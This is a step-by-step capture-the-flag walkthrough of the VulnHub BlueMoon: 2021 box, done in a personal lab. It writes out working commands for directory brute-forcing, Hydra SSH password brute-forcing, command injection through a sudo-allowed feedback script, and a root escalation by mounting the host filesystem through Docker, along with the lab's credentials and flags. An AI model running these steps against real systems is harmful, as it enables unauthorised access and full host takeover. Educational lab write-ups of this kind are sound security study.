# BlueMoon: 2021 — VulnHub Walkthrough

A little while back I decided to pop the **BlueMoon: 2021** box from VulnHub as a way to practice the whole chain such as recon, web enumeration, cred hunting, and privilege escalation. Here are how it went, step by step, with screenshots from my own run.

**Box:** BlueMoon: 2021
**Source:** [VulnHub](http://www.vulnhub.com/entry/bluemoon-2021,679/)
**Goal:** Go from zero access to root, grabbing three flags along the way
**Lab setup:** Kali Linux + BlueMoon, both VirtualBox VMs on the same host-only network

---

## 1. Finding the box on the network

First thing first, i did was figure out what IP from that BlueMoon had grabbed on my host-only network.

```bash
sudo arp-scan --interface=eth1 --localnet
```

This sweeps the local subnet and lists every live host with its MAC address. Alongside my VirtualBox host and another lab VM, a new host showed up as '192.168.56.104'. That MAC prefix ('08:00:27') is VirtualBox own vendor ID, so I knew it was a VM on this network and by the given timing, it had to be BlueMoon.

![arp-scan discovering the target](screenshots/01-arp-scan-discover-target.png)

## 2. Scanning it

With an IP in hand, next was a proper service scan:

```bash
nmap -n -sC -sV -vvv 192.168.56.104
```

(I used `-n` to skip DNS resolution and nmap resolver was throwing an unrelated crash on my setup, so this sidestepped it entirely.)

Three ports came back:
- **21** — FTP (vsftpd 3.0.3)
- **22** — SSH (OpenSSH 7.9p1)
- **80** — HTTP (Apache 2.4.38, page titled "BlueMoon:2021")

![nmap scan results](screenshots/02-nmap-scan-results.png)

## 3. Poking at the website

I opened the site in Firefox and checked the page source and `robots.txt` turns out, nothing useful turned up either place. so, time to brute-force for hidden directories:

```bash
gobuster dir -u http://192.168.56.104 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

This came back with a hidden directory called 'hidden_text', returning a 200.

![gobuster finding hidden_text](screenshots/03-gobuster-directory-brute-force.png)

## 4. The "maintenance" page

Visiting '/hidden_text' showed a plain "Under Maintenance" message with a "Thank You ..." link tucked at the bottom. That link led to a hidden QR code image on the server.

![hidden_text maintenance page](screenshots/04-hidden-text-maintenance-page.png)

## 5. Decoding the QR code

I saved the image and decoded it with `zbarimg` (after sorting out an internet connectivity in my Kali VM).

```bash
sudo apt-get install zbar-tools
zbarimg ~/Downloads/QR_C0d3.png
```

![zbar-tools install](screenshots/05-zbar-tools-install-attempt.png)

The QR code turned out to be a little shell script rather than plain text:

```bash
#!/bin/bash
HOST=ip
USER=userftp
PASSWORD=ftpp@ssword
ftp -inv $HOST user $USER $PASSWORD
bye
EOF
```

Which handed me FTP credentials straight up: 'userftp' / 'ftpp@ssword'.

![decoded QR code](screenshots/07-qr-code-decoded-ftp-creds.png)

My first FTP attempt was with the wrong username by guessing and not reading the text carefuly, which predictably got rejected:

![failed ftp login attempt](screenshots/06-ftp-login-failed-attempt.png)

## 6. Into FTP for real

```bash
ftp 192.168.56.104
```

With the real creds, I was in, and 'ls -la' showed two files waiting:

![ftp login success, file listing](screenshots/08-ftp-login-success-file-listing.png)

```bash
get information.txt
get p_lists.txt
```

- **information.txt** was a message addressed to "robin" hinting that's the SSH username to target.
- **p_lists.txt** was a list of candidate passwords.

![information.txt and p_lists.txt contents](screenshots/09-information-and-passwords-files.png)

## 7. Cracking SSH with Hydra

With a username and a short password list in hand, this was a job for Hydra:

```bash
hydra -l robin -P p_lists.txt ssh://192.168.56.104
```

It found a match almost immediately: 'robin' / 'k4rv3ndh4nh4ck3r'.

![hydra cracking the ssh password](screenshots/10-hydra-ssh-password-cracked.png)

## 8. Shell access and flag #1

```bash
ssh robin@192.168.56.104
```

![logged in as robin over ssh](screenshots/11-ssh-login-as-robin.png)

Sitting right in the home directory was 'user1.txt':

```bash
cat user1.txt
```

**Flag 1:** 'Fl4g{u5er1r34ch3d5ucc355fully}'

![flag 1 captured](screenshots/12-flag1-captured.png)

## 9. Escalating to jerry

Robin's home directory had a 'project' folder containing 'feedback.sh'. Checking 'sudo -l' revealed robin could run that script as another user, **jerry**, without a password:

```bash
sudo -l
```
```
User robin may run the following commands on bluemoon:
    (jerry) NOPASSWD: /home/robin/project/feedback.sh
```

Reading the script explained why that's dangerous because it takes freeform "feedback" input and executes it directly as a shell command, no sanitization at all:

```bash
read -p "Enter You FeedBack About This Target Machine : " feedback
...
$feedback 2>/dev/null
```

![feedback.sh contents and sudo -l output](screenshots/13-feedback-script-and-sudo-l.png)

So running the script with sudo and feeding it '/bin/bash' as the "feedback" popped a shell running as jerry instead:

```bash
sudo -u jerry /home/robin/project/feedback.sh
# Name: anything
# Feedback: /bin/bash
```

That dropped me into jerry's shell, and 'user2.txt' was sitting right there:

**Flag 2:** 'Fl4g{Y0ur34ch3du53r25uc355ful1y}'

![escalated to jerry, flag 2 captured](screenshots/14-escalated-to-jerry-flag2.png)

## 10. Root, by way of Docker

Checking jerry's group memberships was the next move:

```bash
id
groups
```

Jerry was in the **docker** group and being in that group without any extra sudo rights is effectively root-equivalent, because you can mount the host filesystem into a container and chroot into it.

![jerry in the docker group](screenshots/15-jerry-docker-group-confirmed.png)

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

This mounts the host's entire '/' into the container, then chroots into that mount by meaning commands run "inside" the container are actually operating on the real host filesystem, with container root mapping straight to host root.

`whoami` confirmed it: **root**. From there, '/root/root.txt' held the last flag.

```bash
cat /root/root.txt
```

![root shell via docker, final flag](screenshots/16-root-shell-via-docker-final-flag.png)

---

## Summary

| Stage | Technique | Result |
|---|---|---|
| Recon | `arp-scan`, `nmap` | Found host, open ports 21/22/80 |
| Web enum | `gobuster` | Found hidden `/hidden_text` directory |
| Cred hunting | QR code decode (`zbarimg`) | FTP creds: `userftp` / `ftpp@ssword` |
| FTP loot | `ftp` | Username hint ("robin") + password list |
| Brute force | `hydra` | SSH creds: `robin` / `k4rv3ndh4nh4ck3r` |
| User flag | SSH login | `Fl4g{u5er1r34ch3d5ucc355fully}` |
| Priv esc #1 | Sudo misconfig (`feedback.sh` command injection) | Shell as `jerry` |
| User flag 2 | — | `Fl4g{Y0ur34ch3du53r25uc355ful1y}` |
| Priv esc #2 | Docker group → filesystem mount + chroot | Root shell |
| Root flag | `/root/root.txt` | Captured |

**Takeaways:**
- Scripts that 'eval'/execute raw user input (even indirectly, like '$feedback') are a command injection waiting to happen — always a red flag in a sudoers entry.
- Being in the 'docker' group is effectively equivalent to root on the host. It should be treated with the same care as sudo access, not handed out casually.
- QR codes, steganography, and other "hidden in plain sight" tricks are common in CTF-style boxes like this — always worth checking what a stray link or image actually points to.

---

*Done entirely in a personal lab (Kali Linux + VulnHub VM on an isolated host-only network) for educational purposes.*
